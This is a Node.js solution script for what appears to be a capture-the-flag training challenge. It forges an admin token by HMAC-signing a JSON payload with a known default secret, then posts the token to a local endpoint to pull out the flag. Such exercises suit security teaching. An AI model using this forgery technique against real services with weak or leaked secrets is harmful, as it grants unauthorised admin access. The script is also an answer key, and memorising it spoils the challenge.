#!/usr/bin/env node
// Challenge 12 - Forged Token: sign admin payload with HMAC-SHA256 to reveal flag 12.
// Usage: node solutions/12-forged-token.js [base_url]
const crypto = require('crypto');
const BASE = process.argv[2] || 'http://localhost:3000';
const SECRET = process.env.CHALLENGE_12_SECRET || 'campusmart-secret';

(async () => {
  const payload = Buffer.from(JSON.stringify({ user: 'admin', role: 'admin' }), 'utf8').toString('base64url');
  const sig = crypto.createHmac('sha256', SECRET).update(payload).digest('base64url');
  const token = `${payload}.${sig}`;

  const res = await fetch(`${BASE}/challenges/12`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ token }),
  });
  if (!res.ok) throw new Error(`request failed with HTTP ${res.status}`);

  const html = await res.text();
  const flag = html.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found in response');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
